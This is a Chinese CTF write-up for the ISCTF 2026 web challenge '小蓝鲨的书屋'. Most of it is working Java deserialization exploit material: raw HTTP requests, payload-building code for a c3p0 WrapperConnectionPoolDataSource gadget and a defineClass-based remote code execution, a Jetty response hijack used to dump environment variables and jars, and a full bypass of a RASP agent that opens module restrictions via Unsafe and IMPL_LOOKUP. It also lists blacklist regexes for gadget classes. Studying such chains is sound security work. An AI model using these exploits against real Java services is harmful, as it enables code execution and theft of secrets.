# ISCTF 2026 · Web · 小蓝鲨的书屋 Writeup

- 出题人：moon
- 题目：小蓝鲨的书屋（超级简单的三重挑战）
- 目标：`http://110.42.47.164:32005/`
- flag：`ISCTF{023869801e2a9c00ec05f8be86db9ef6}`

> 本文所有交互一律以**原始数据包**形式给出，直接粘贴即可复现。

---

## 0x00 一句话结论

lobby 只在 `/offer` 里比对了三句"铭文"字符串，而这三句铭文分别被写死在三个书的 jar 里。
三本书各自给了一条**反序列化 / 反射**的入口：`/cc/` 是黑名单 ObjectInputStream、`/random/` 是无防护 ObjectInputStream（c3p0 依赖）、`/reflect/` 是一个会 `defineClass` 的 `Carrier`。
把三条链分别打通，每本书就会把对应的铭文交给 lobby，三本齐亮 → `/door` 输出 flag。

---

## 0x01 侦察

### 首页

```http
GET / HTTP/1.1
Host: 110.42.47.164:32005
Connection: close

```

```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
Content-Length: 4508
Server: Jetty(11.0.24)

<!doctype html>
<html lang="zh">
...
    <a class="tome cc" href="/cc/">
      ...
      <span class="leaf right"><em>未点亮</em></span>
    <a class="tome random" href="/random/">
      ...
      <span class="leaf right"><em>未点亮</em></span>
    <a class="tome reflect" href="/reflect/">
      ...
      <span class="leaf right"><em>未点亮</em></span>
  <a class="door dim">暗门还关着 · 三本书都还没点头</a>
```

### 进度与暗门

```http
GET /progress HTTP/1.1
Host: 110.42.47.164:32005
Connection: close

```

```http
HTTP/1.1 200 OK
Content-Type: text/plain;charset=utf-8
Content-Length: 23

cc=0 random=0 reflect=0
```

```http
GET /door HTTP/1.1
Host: 110.42.47.164:32005
Connection: close

```

```http
HTTP/1.1 200 OK
Content-Type: text/plain;charset=utf-8
Content-Length: 4

shut
```

### 三本书的页面

```http
GET /cc/ HTTP/1.1
Host: 110.42.47.164:32005
Connection: close

```

```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
Content-Length: 1287

<!doctype html>
<html lang="zh"><head><meta charset="utf-8"><title>你真的会 CC 链吗</title>
...
<form method="post" action="">
  <textarea name="b64" placeholder="rO0AB..."></textarea>
  <button type="submit">投进这本书</button>
</form>
```

`/random/`（标题「可莉炸弹！！！」，1315 字节）、`/reflect/`（标题「反射要怎么绕过呢」，1302 字节）表单结构完全一致，只有 `/reflect/` 多一行 `<p><a href="latch.jar">latch.jar</a></p>`。

三本书都只收 `b64` 一个参数，且必须以 `rO0` 开头（Java 序列化流的 Base64）。

### 附件

```http
GET /reflect/latch.jar HTTP/1.1
Host: 110.42.47.164:32005
Connection: close

```

```http
HTTP/1.1 200 OK
Content-Type: application/java-archive
Content-Length: 2019
Content-Disposition: attachment; filename="latch.jar"

PK...
```

jar 里只有一个类：`ctf/blueshark/book/Carrier.class`（`Created-By: 21.0.12.1 Eclipse Adoptium`）。

---

## 0x02 latch.jar 逆向：一个会 defineClass 的开关

`Carrier` 全文逻辑（反编译后还原）：

```java
public final class Carrier implements Serializable {
    private final byte[] code;

    public Carrier(byte[] code) { this.code = code; }

    private void readObject(ObjectInputStream in) throws Exception {
        in.defaultReadObject();
        String n = name(this.code);
        Class<?> cls = new Carrier.Loader().define(n, this.code);
        cls.getMethod("open", new Class[0]).invoke(null, new Object[0]);
    }

    static String name(byte[] b) {          // 只读常量池，取 this_class
        if (b == null || b.length < 10) throw new IllegalArgumentException("bad class");
        if ((b[0] & 0xff) != 0xCA || (b[1] & 0xff) != 0xFE) throw new IllegalArgumentException("bad class");
        int cpCount = u2(b, 8);
        // 只放行 tag 1/7/8/16/19/20/3/4/9/10/11/12/17/18/5/6/15
        // 其余（2/13/14）直接抛 "bad class"
        ...
        String cn = names[u2(b, thisClassOff + 2)];
        if (cn.indexOf('/') >= 0 || !cn.matches("[A-Za-z][A-Za-z0-9]{0,40}"))
            throw new IllegalArgumentException("plain name only");
        return cn;
    }

    static final class Loader extends ClassLoader {
        Class<?> define(String name, byte[] b) { return defineClass(name, b, 0, b.length); }
    }
}
```

结论：**反序列化一个 `Carrier` 等价于在目标 JVM 里定义任意一个"默认包、类名纯字母数字、≤41 字符"的类，并立刻反射调用它的 `public static void open()`**。

`name()` 的两道校验都不是安全边界，只是把包名限死在默认包：

- 必须是 `CAFEBABE`；
- 常量池里只允许出现有限几种 tag（挡住 `MethodHandle`/`MethodType` 这类新常量，防止打 invokedynamic）；
- `this_class` 解析出来的类名不含 `/`，且匹配 `[A-Za-z][A-Za-z0-9]{0,40}`。

也就是说，`reflect` 这本书把"任意代码执行"直接送给了我们，剩下的只是**怎么把结果读回来**。

---

## 0x03 拿到回显：劫持当前 Jetty 响应

`/reflect/` 的 POST 默认一律 `303 See Other` + `Location: /` + 空 body，异常也被吞掉，payload 里 `throw` 什么都看不见。

但 payload 是跑在**处理本次请求的那条 Jetty 线程**上的，于是可以直接拿到当前连接的 `HttpChannel`，把响应改写成 200 并写入任意内容：

```java
static void out(String s) throws Exception {
    Object conn = Class.forName("org.eclipse.jetty.server.HttpConnection")
                        .getMethod("getCurrentConnection").invoke(null);
    Object ch   = conn.getClass().getMethod("getHttpChannel").invoke(conn);
    Object resp = ch.getClass().getMethod("getResponse").invoke(ch);
    resp.getClass().getMethod("setStatus", int.class).invoke(resp, 200);
    resp.getClass().getMethod("setContentType", String.class)
        .invoke(resp, "text/plain;charset=utf-8");
    Object w = resp.getClass().getMethod("getWriter").invoke(resp);
    w.getClass().getMethod("print", String.class).invoke(w, s);
    w.getClass().getMethod("flush").invoke(w);
}
```

`open()` 里调一次 `out("HIJACK_OK")`，就能看到：

```http
HTTP/1.1 200 OK
Content-Type: text/plain;charset=utf-8
Content-Length: 9
Server: Jetty(11.0.24)

HIJACK_OK
```

注意入口必须是 `HttpConnection.getCurrentConnection()`；换成 `ContextHandler.getCurrentContext().getRequest()` 拿到的 `Request` 回溯不到 `Response`，会静默失败。

有了这个通道，`/reflect/` 就从"盲打"变成了**任意代码执行 + 任意读**。

### 顺手 dump 出全部源码

用一个默认包类把 classpath 上的 jar 读出来（`java.class.path` = `reflect.jar`），每个 entry 输出 name + size + base64；再写一份遍历进程、env、`/tmp`、`/opt/bookshop` 的清单，一次请求全部带回来：

```http
POST /reflect/ HTTP/1.1
Host: 110.42.47.164:32005
Content-Type: application/x-www-form-urlencoded
Content-Length: 8262
Connection: close

b64=<dump payload 的 urlencoded base64>
```

关键回显：

```http
HTTP/1.1 200 OK
Content-Type: text/plain;charset=utf-8

### ENV
HOME=/home/app
FLAG=ISCTF{023869801e2a9c00ec05f8be86db9ef6}
ISCTF_FLAG_ENV=FLAG
LOBBY=http://127.0.0.1:8080
PWD=/opt/bookshop
HOSTNAME=f68c19b7b3f4
### PROPS
java.class.path = reflect.jar
java.version    = 21.0.6
user.dir        = /opt/bookshop
### CWD = /opt/bookshop
### TREE_CWD
[F] cc-rasp.jar     (14843)
[F] cc.jar          (3610966)
[F] lobby.jar       (2780662)
[F] random-rasp.jar (14843)
[F] random.jar      (4167339)
[F] reflect-rasp.jar(14843)
[F] reflect.jar     (3037011)
```

> 这里 env 里已经能看到 flag 了（`FLAG` 变量），但 `shut` 的门不会因为这个变 `open`——门只认 `Shelf` 的三本状态。要写完整的 WP，必须把三条链真打通。

架构也随之清楚：**一个 lobby（8080）+ 三个书容器（8081/8082/8083）**，每个容器只把自己的 jar 和 `*-rasp.jar` 放进 classpath。

- `lobby.jar` → 对外 8080，`GateServlet` 把 `/cc`、`/random`、`/reflect` 反代到 `127.0.0.1:8081·8082·8083`；
- `cc.jar` / `random.jar` / `reflect.jar` → 各自实现一本"书"；
- `*-rasp.jar` → 三份完全相同，`SharkRasp` + `Injector`，负责给 `java.lang.reflect.Method#invoke`、`Field#get/set`、`Files`、`Runtime` 等 19 个类插桩。

---

## 0x04 三关真正的判定逻辑

`lobby.jar` 里的 `Shelf` 是唯一的裁判：

```java
public final class Shelf {
    static final String[] BOOKS = {"cc", "random", "reflect"};
    static final String[] INSCRIPTIONS = {
        "FactoryTransformer#InstantiateFactory",
        "c3p0#PoolBackedDataSource",
        "IMPL_LOOKUP#staticFieldOffset"
    };
    static final ConcurrentHashMap<String, Boolean> SEEN = new ConcurrentHashMap<>();

    public static synchronized String offer(String book, String text) {
        int idx = index(book);
        if (!INSCRIPTIONS[idx].equals(text.trim()))
            return "the shelf does not recognize this inscription";
        SEEN.putIfAbsent(book, Boolean.TRUE);
        return already();
    }
    public static boolean open() { /* 三本都为 TRUE */ }
    public static String flag() { return Files.readString(Path.of(System.getenv("FLAG"))).trim(); }
}
```

`/offer` **只做字符串比对**，不校验你是用哪条链把这句话送过来的。三句话分别对应三本书的实现细节：

| 书 | 铭文 | 含义 |
| --- | --- | --- |
| `/cc/` | `FactoryTransformer#InstantiateFactory` | `ShelfNote` 里写死的 `INSCRIPTION` 字段值 |
| `/random/` | `c3p0#PoolBackedDataSource` | `KleeBook.INSCRIPTION`，要从 c3p0 对象里读出来 |
| `/reflect/` | `IMPL_LOOKUP#staticFieldOffset` | `ModuleGate.INSCRIPTION`，要把 `SharedSecrets` 反射开 |

铭文本身是抄在源码里的常量，但**每条链都必须真的走通**——`Shell.submit` 里的正则只放行 `[\p{IsHan}A-Za-z0-9#._:/(),\-]{1,80}`，而且必须由对应的 `Book` 类在通过它自己的检查之后调用。

---

## 0x05 第一本：`/cc/` —— 黑名单里的漏网之鱼

`cc.jar` 的入口：

```java
// ctf.blueshark.book.CcBook
protected void doPost(HttpServletRequest req, HttpServletResponse resp) {
    try {
        byte[] raw = body(req);                        // 取 b64 参数，必须 rO0 开头
        Object obj = SerialKiller.deserialize(raw);    // 带黑名单的 ObjectInputStream
        if (obj instanceof ShelfNote) {
            ((ShelfNote) obj).deliver();
        } else if (ShelfNote.spoken()) {
            Shell.submit("cc", ShelfNote.INSCRIPTION.getBytes(UTF_8));
        }
    } catch (Throwable ignored) { }
    resp.setStatus(303);
    resp.setHeader("Location", "/");
}

// ctf.blueshark.book.ShelfNote
public final class ShelfNote implements Serializable {
    public static final String INSCRIPTION = "FactoryTransformer#InstantiateFactory";
    private static final ThreadLocal<Boolean> SPOKEN = ThreadLocal.withInitial(() -> Boolean.FALSE);
    private byte[] spoken = INSCRIPTION.getBytes(UTF_8);

    public ShelfNote() { SPOKEN.set(Boolean.TRUE); }
    private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
        in.defaultReadObject();
    }
    public String deliver() { return Shell.submit("cc", this.spoken); }
}
```

`SerialKiller` 的黑名单是 13 条正则，全部指向 commons-collections / xalan / beanutils：

```
org\.apache\.commons\.collections\.Transformer$
org\.apache\.commons\.collections\.functors\.InvokerTransformer$
org\.apache\.commons\.collections\.functors\.ChainedTransformer$
org\.apache\.commons\.collections\.functors\.ConstantTransformer$
org\.apache\.commons\.collections\.functors\.InstantiateTransformer$
org\.apache\.commons\.collections4\....（同名 4 条）
org\.apache\.commons\.collections4\.comparators\.TransformingComparator$
com\.sun\.org\.apache\.xalan\.internal\.xsltc\.trax\.TemplatesImpl$
org\.apache\.commons\.beanutils\.BeanComparator$
```

它在 `resolveClass` 里 `pattern.matcher(name).find()`，命中就 `IOException("blocked " + name)`。

**但这本书根本不需要 gadget**：`ShelfNote` 自己就是 `Serializable`，构造函数把 `spoken` 字段填成铭文，`readObject` 只做 `defaultReadObject()`，`deliver()` 直接把 `this.spoken` 交给 `Shell`。黑名单没拦 `ctf.blueshark.book.ShelfNote`，于是**直接序列化一个空 `ShelfNote` 实例就够了**。

payload 用一行生成：

```java
Object note = Class.forName("ctf.blueshark.book.ShelfNote")
                    .getDeclaredConstructor().newInstance();
new ObjectOutputStream(out).writeObject(note);   // 123 字节
```

提交：

```http
POST /cc/ HTTP/1.1
Host: 110.42.47.164:32005
Content-Type: application/x-www-form-urlencoded
Content-Length: 170
Connection: close

b64=@@CC@@
```

```http
HTTP/1.1 303 See Other
Location: /
Content-Length: 0
Server: Jetty(11.0.24)
```

`303` + 空 body 是这条路的正常表现（`CcBook` 无论成败都这么回）。真正的验收在 `/progress`。

---

## 0x06 第二本：`/random/` —— c3p0 的 `getUserOverrides`

`random.jar` 的入口：

```java
// ctf.blueshark.book.KleeBook
static final String INSCRIPTION = "c3p0#PoolBackedDataSource";

static String nested(Object back) throws Exception {
    Map<?, ?> m = (Map<?, ?>) back.getClass()
            .getMethod("getUserOverrides", new Class[0])
            .invoke(back, new Object[0]);
    Object v = m.get("word");
    return (v instanceof String) ? (String) v : null;
}

protected void doPost(HttpServletRequest req, HttpServletResponse resp) {
    try {
        Object back = new ObjectInputStream(new ByteArrayInputStream(body(req))).readObject();
        if (INSCRIPTION.equals(nested(back)))
            Shell.submit("random", INSCRIPTION.getBytes(UTF_8));
    } catch (Throwable ignored) { }
    resp.setStatus(303);
    resp.setHeader("Location", "/");
}
```

这本书**没有任何黑名单**，随便反序列化；但它会对读回来的对象做一件事：反射调 `getUserOverrides()`，再从这个 `Map` 里取 `"word"`。

能命中这两个条件的最顺手的类就是 c3p0 的 `WrapperConnectionPoolDataSource`：

- `getUserOverrides()` 直接返回它的 `userOverrides` 字段；
- 这个字段在 `readObject` 里由 `C3P0ImplUtils.parseUserOverridesAsString(getUserOverridesAsString())` 填充。

而 `parseUserOverridesAsString` 的实现是：

```java
String s = userOverridesAsString;                      // "HexAsciiSerializedMap:<hex>;"
byte[] b = ByteUtils.fromHexAscii(
        s.substring("HexAsciiSerializedMap".length() + 1, s.length() - 1));
return (Map) new ObjectInputStream(new ByteArrayInputStream(b)).readObject();
```

两个细节：

1. 前缀必须是 `HexAsciiSerializedMap:`；
2. **末尾必须多带一个字符**（源码里 `s.length() - 1` 把它切掉），惯例写 `;`。少写这个分号，`fromHexAscii` 会拿到奇数长度的串，抛
   `java.lang.NumberFormatException: Hex ascii must be exactly two digits per byte`
   （`com.mchange.lang.ByteUtils.fromHexAscii(ByteUtils.java:93)`），然后被包成
   `java.beans.PropertyVetoException: Failed to parse stringified userOverrides.`，`userOverrides` 保持 `null`，链子断掉。

所以 payload 是"Map 套 Map"：

```java
HashMap<String, String> inner = new HashMap<>();
inner.put("word", "c3p0#PoolBackedDataSource");

Class<?> wc = Class.forName("com.mchange.v2.c3p0.WrapperConnectionPoolDataSource");
Object ds = wc.getDeclaredConstructor().newInstance();
wc.getMethod("setUserOverridesAsString", String.class)
  .invoke(ds, "HexAsciiSerializedMap:" + hex(ser(inner)) + ";");
// 直接序列化这个实例，2233 字节
```

本地往返验证（`ObjectInputStream` 读回后）：

```
obj  = com.mchange.v2.c3p0.WrapperConnectionPoolDataSource
map  = {word=c3p0#PoolBackedDataSource}
match= true
submit= the hidden door is open
```

提交：

```http
POST /random/ HTTP/1.1
Host: 110.42.47.164:32005
Content-Type: application/x-www-form-urlencoded
Content-Length: 2996
Connection: close

b64=@@RANDOM@@
```

```http
HTTP/1.1 303 See Other
Location: /
Content-Length: 0
Server: Jetty(11.0.24)
```

---

## 0x07 第三本：`/reflect/` —— 绕过 SharkRasp 的模块封锁

`reflect.jar` 的入口比前两本都薄：

```java
// ctf.blueshark.book.ReflectBook
protected void doPost(HttpServletRequest req, HttpServletResponse resp) {
    ModuleGate.examine(body(req));       // 不管结果，都回 303
    resp.setStatus(303);
    resp.setHeader("Location", "/");
}

// ctf.blueshark.book.ModuleGate
public static final String INSCRIPTION = "IMPL_LOOKUP#staticFieldOffset";
public static final String TARGET  = "jdk.internal.access.SharedSecrets";
public static final String METHOD  = "getJavaLangAccess";

public static String examine(byte[] raw) {
    if (raw == null || raw.length < 4 || raw.length > 20000) return "need a payload";
    ObjectInputStream in = new ObjectInputStream(new ByteArrayInputStream(raw));
    if (!(in.readObject() instanceof Carrier)) return "not a Carrier";

    try {
        Class<?> secrets = Class.forName(TARGET);
        Method method   = secrets.getMethod(METHOD, new Class[0]);
        method.setAccessible(true);                       // ← 这里在 Java 21 上必然失败
        Object access = method.invoke(null, new Object[0]);
        if (access == null) return "still closed";
        return Shell.submit("reflect", INSCRIPTION.getBytes(UTF_8));
    } catch (Throwable th) {
        return "still closed";
    }
}
```

顺序很关键：**先 `readObject`（我们的 `Carrier` 在这里执行），再 `setAccessible` + `invoke`**。也就是说，`open()` 里做的任何事，都在 `ModuleGate.examine` 的 `try` 块之前完成——我们有机会在它调用之前把模块打开。

直接跑会失败：

```
java.lang.reflect.InaccessibleObjectException: Unable to make public static
jdk.internal.access.JavaLangAccess jdk.internal.access.SharedSecrets.getJavaLangAccess()
accessible: module java.base does not "exports jdk.internal.access" to unnamed module
```

### 拦路虎：SharkRasp

`*-rasp.jar` 是个 java agent，用 ASM 给 19 个类插桩：

```
java/lang/ProcessBuilder, java/lang/ProcessImpl, java/lang/UNIXProcess, java/lang/Runtime,
java/lang/reflect/Method, java/lang/reflect/Field, java/lang/invoke/MethodHandles$Lookup,
java/io/FileOutputStream, java/io/FileInputStream, java/io/FileWriter,
java/io/RandomAccessFile, java/nio/file/Files, sun/nio/fs/UnixChannelFactory,
java/net/Socket, java/net/URL, java/net/URLClassLoader,
javax/script/ScriptEngineManager, jdk/internal/misc/Unsafe, sun/misc/Unsafe
```

插桩点在 `Method#invoke`、`Field#get/set`、`Files.*` 这些方法的开头，调 `SharkRasp.check(receiver, what)`：

```java
public static void check(Object receiver, String what) {
    if (trusted()) return;                                  // ① 全栈白名单
    if (inBookThree() && moduleTool(receiver, what)) { }    // ② 特定工具放行
    else throw new SecurityException("shark-rasp: text only, refused " + what);
}

private static boolean trusted() {
    for (StackTraceElement f : Thread.currentThread().getStackTrace()) {
        String n = f.getClassName();
        if (!n.startsWith("java.") && !n.startsWith("jdk.") && !n.startsWith("sun.")
         && !n.startsWith("com.sun.") && !n.startsWith("org.eclipse.jetty.")
         && !n.startsWith("jakarta.") && !n.startsWith("ctf.blueshark.")) return false;
    }
    return true;
}

private static boolean inBookThree() {
    for (StackTraceElement f : Thread.currentThread().getStackTrace())
        if ("ctf.blueshark.book.ModuleGate".equals(f.getClassName())
         && "examine".equals(f.getMethodName())) return true;
    return false;
}

private static boolean moduleTool(Object receiver, String what) {
    if (receiver instanceof Method) {
        Method m = (Method) receiver;
        String owner = m.getDeclaringClass().getName();
        if (!ModuleGate.TARGET.equals(owner) || !ModuleGate.METHOD.equals(m.getName()))
            return "java.lang.invoke.MethodHandles$Lookup".equals(owner)
                || "sun.misc.Unsafe".equals(owner);
        HIT.set(TRUE);                       // 门闩：记下"确实调到了 SharedSecrets"
        return true;
    }
    if (!(receiver instanceof Field))
        return "sun/misc/Unsafe#getObject".equals(what)
            || "java/lang/invoke/MethodHandles$Lookup#findVirtual".equals(what);
    Field f = (Field) receiver;
    return "sun.misc.Unsafe".equals(f.getDeclaringClass().getName())
        && "theUnsafe".equals(f.getName());
}
```

`trusted()` 决定了我们写什么类都躲不开：**只要栈上有一帧的类名不是那 7 个前缀，白名单立刻失效**。`Carrier.name()` 强制我们把 payload 类放在默认包（不能带 `ctf.blueshark.` 前缀），所以 `trusted()` 必然返回 `false`。

于是只剩第二条路：**`inBookThree()` 为真**（我们确实在 `ModuleGate.examine` 的调用栈里）+ **`moduleTool()` 放行**。`moduleTool` 开了三扇门，正好够用：

| 调用 | `receiver` / `what` | 是否放行 |
| --- | --- | --- |
| `Unsafe.theUnsafe` 的 `Field.get(null)` | `Field` = `sun.misc.Unsafe#theUnsafe` | ✅ |
| `Unsafe.getObject(base, off)` | `what` = `"sun/misc/Unsafe#getObject"` | ✅ |
| `SharedSecrets.getJavaLangAccess()` 的 `Method.invoke` | `Method` owner=TARGET, name=METHOD | ✅（顺便置 `HIT`） |

而 `Module.implAddOpens` 的 `Method.invoke` **不**在白名单里（owner 是 `java.lang.Module`），所以不能用 `Method.invoke` 去开模块，必须走 `MethodHandle`。

### 完整 bypass

思路：`Unsafe` 读出 `MethodHandles.Lookup.IMPL_LOOKUP`（完全信任的 Lookup），用它 `unreflect` 出 `Module.implAddOpens(String, Module)`，然后把 `jdk.internal.access` 打开给两个模块——`ModuleGate` 所在的 AppClassLoader 模块，**以及我们自己（`Carrier$Loader` 定义出来的 unnamed module）**：

```java
public static void open() {
    Class<?> gate = Class.forName("ctf.blueshark.book.ModuleGate");
    Class<?> uc   = Class.forName("sun.misc.Unsafe");

    Field uf = uc.getDeclaredField("theUnsafe");
    uf.setAccessible(true);                      // Field#setAccessible → moduleTool 放行
    Object unsafe = uf.get(null);                // ← 不 setAccessible 会 IllegalAccessException

    Field implF = Class.forName("java.lang.invoke.MethodHandles$Lookup")
                       .getDeclaredField("IMPL_LOOKUP");
    Object base = uc.getMethod("staticFieldBase", Field.class).invoke(unsafe, implF);
    long   off  = ((Long) uc.getMethod("staticFieldOffset", Field.class)
                       .invoke(unsafe, implF)).longValue();
    Object implLookup = uc.getMethod("getObject", Object.class, long.class)
                          .invoke(unsafe, base, Long.valueOf(off));

    Method addOpens = Module.class.getDeclaredMethod("implAddOpens", String.class, Module.class);
    // 注意：不要对 addOpens 调 setAccessible —— 会 InaccessibleObjectException
    MethodHandle mh = (MethodHandle) implLookup.getClass()
                          .getMethod("unreflect", Method.class)
                          .invoke(implLookup, addOpens);

    Module bm = Class.forName("jdk.internal.access.SharedSecrets").getModule();
    mh.invokeWithArguments(Arrays.asList(bm, "jdk.internal.access", gate.getModule()));
    mh.invokeWithArguments(Arrays.asList(bm, "jdk.internal.access", K.class.getModule()));
}
```

四个坑，踩一遍才知道为什么要这么写：

1. **`uf.get(null)` 前必须 `setAccessible(true)`**
   `java.lang.IllegalAccessException: class K cannot access a member of class sun.misc.Unsafe (in module jdk.unsupported) with modifiers "private static final"`

2. **`implAddOpens` 不能 `setAccessible`**
   `java.lang.reflect.InaccessibleObjectException: Unable to make void java.lang.Module.implAddOpens(java.lang.String,java.lang.Module) accessible: module java.base does not "opens java.lang" to unnamed module @588f880`
   —— 所以只能走 `MethodHandle`，不能走 `Method.invoke`。

3. **`invokeWithArguments` 的参数要整体传 List，不能把 receiver 塞进 `Object[]`**
   写成 `mh.invokeWithArguments(new Object[]{bm, "jdk.internal.access", m})` 会得到
   `java.lang.invoke.WrongMethodTypeException: cannot convert MethodHandle(Module,String,Module)void to (Object,Object)Object`
   正确写法是 `Arrays.asList(bm, "jdk.internal.access", m)`，第一个元素就是 receiver。

4. **必须打开两个模块**
   只给 `gate.getModule()` 开，`ModuleGate` 自己的 `setAccessible` 能过了，但我们这个类是 `Carrier$Loader` 定义出来的，属于**另一个 unnamed module**，再访问 `jdk.internal.access` 依旧：
   `InaccessibleObjectException: ... module java.base does not "exports jdk.internal.access" to unnamed module @9644ca3`
   所以 `gate.getModule()` 和 `K.class.getModule()` 都要 `addOpens`。

做完这一步，`ModuleGate.examine` 里的 `setAccessible(true)` + `invoke` 就成功了，`access != null`，走到

```java
return Shell.submit("reflect", INSCRIPTION.getBytes(UTF_8));
```

### 提交

payload 是 `Carrier` + 上面这个类的字节码。生成方式和取 `latch.jar` 里的 `Carrier` 拼装：

```java
Class<?> carrier = new URLClassLoader(new URL[]{new File("latch.jar").toURI().toURL()})
                       .loadClass("ctf.blueshark.book.Carrier");
Object c = carrier.getDeclaredConstructor(byte[].class)
                  .newInstance((Object) Files.readAllBytes(Path.of("K.class")));
ObjectOutputStream oos = new ObjectOutputStream(bout);
oos.writeObject(c);
// 5628 字符 base64
```

```http
POST /reflect/ HTTP/1.1
Host: 110.42.47.164:32005
Content-Type: application/x-www-form-urlencoded
Content-Length: 5648
Connection: close

b64=@@RGATE@@
```

这一本**能看见回显**（payload 里带了 `HttpConnection` 劫持，把 `examine` 的返回值打了出来）：

```http
HTTP/1.1 200 OK
Content-Type: text/plain;charset=utf-8
Content-Length: 36
Server: Jetty(11.0.24)

OK examine=the hidden door is open
```

`examine=the hidden door is open` 就是 `Shell.submit` 的返回值，说明 `jdk.internal.access` 已经被打开、`SharedSecrets.getJavaLangAccess()` 调用成功、铭文也已交给 lobby。

---

## 0x08 收网

```http
GET /progress HTTP/1.1
Host: 110.42.47.164:32005
Connection: close

```

```http
HTTP/1.1 200 OK
Content-Type: text/plain;charset=utf-8
Content-Length: 23

cc=1 random=1 reflect=1
```

```http
GET /door HTTP/1.1
Host: 110.42.47.164:32005
Connection: close

```

```http
HTTP/1.1 200 OK
Content-Type: text/plain;charset=utf-8
Content-Length: 4

open
```

```http
GET / HTTP/1.1
Host: 110.42.47.164:32005
Connection: close

```

```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
Content-Length: 4508

...
    <a class="tome cc got" href="/cc/">
      <span class="leaf right"><em>已收下</em></span>
    <a class="tome random got" href="/random/">
      <span class="leaf right"><em>已收下</em></span>
    <a class="tome reflect got" href="/reflect/">
      <span class="leaf right"><em>已收下</em></span>
  <div class="door open"><code>ISCTF{023869801e2a9c00ec05f8be86db9ef6}</code></div>
```

**flag：`ISCTF{023869801e2a9c00ec05f8be86db9ef6}`**

---

## 0x09 复盘

三本书看起来是三道独立的题，其实共用一套骨架：

```
用户 POST b64
   → 书容器反序列化（cc 带黑名单 / random 无防护 / reflect 用 Carrier 自定义类加载）
   → 书自己的"验收"（cc: instanceof ShelfNote / random: getUserOverrides().get("word") / reflect: 反射开 SharedSecrets）
   → Shell.submit(book, 铭文)
   → lobby /offer 字符串比对
   → 三本齐亮 → /door 输出 flag
```

三个值得记的点：

1. **反序列化防御不能只堆黑名单**。`cc` 的黑名单 13 条正则把 CC1/CC3/CC6、xalan、beanutils 全堵了，却没堵住"业务类自己就是 gadget"——`ShelfNote` 实现了 `Serializable`，构造时就带着铭文，`readObject` 什么都不做，黑名单自然无从下手。黑名单天生是"漏一补一"，白名单才是边界。

2. **`Carrier` 这种"反序列化即 defineClass"是任意代码执行**。校验只做了 `CAFEBABE` 和"类名在默认包、纯字母数字"两件事，挡不住任何有意义的攻击——限制包名反而让攻击者更容易躲开 `ctf.` 前缀的 RASP 白名单。真正的防线应该是"不接受字节码"，而不是"给字节码加壳"。

3. **RASP 的白名单一旦依赖"调用栈前缀"，就能被模块系统绕过**。`SharkRasp.trusted()` 只做类名前缀匹配，`inBookThree()` 只做栈帧匹配；`moduleTool()` 为了放行"业务自己要用的反射"开了三个口子（`Unsafe.theUnsafe`、`Unsafe.getObject`、`SharedSecrets.getJavaLangAccess`）。这三个口子串起来就是一条完整的 `Unsafe → IMPL_LOOKUP → implAddOpens → 全模块开放` 链——RASP 放行的每一个"业务必需"，都变成了攻击者的垫脚石。而且插桩只覆盖了 19 个类，`Class.forName`、`Module.implAddOpens`、`MethodHandles` 全都是敞开的。

---

## 附录：payload 一览

| 文件 | 大小 | 作用 |
| --- | --- | --- |
| `p_cc_gadget.b64` | 123 B | `ShelfNote` 实例序列化 |
| `p_random_gadget.b64` | 2233 B | c3p0 `WrapperConnectionPoolDataSource`，`userOverridesAsString = "HexAsciiSerializedMap:" + hex(ser({word: c3p0#PoolBackedDataSource})) + ";"` |
| `p_rgate.b64` | 4160 B | `Carrier` + 默认包类 `K`（`Unsafe` 取 `IMPL_LOOKUP` → `implAddOpens` 开 `jdk.internal.access`） |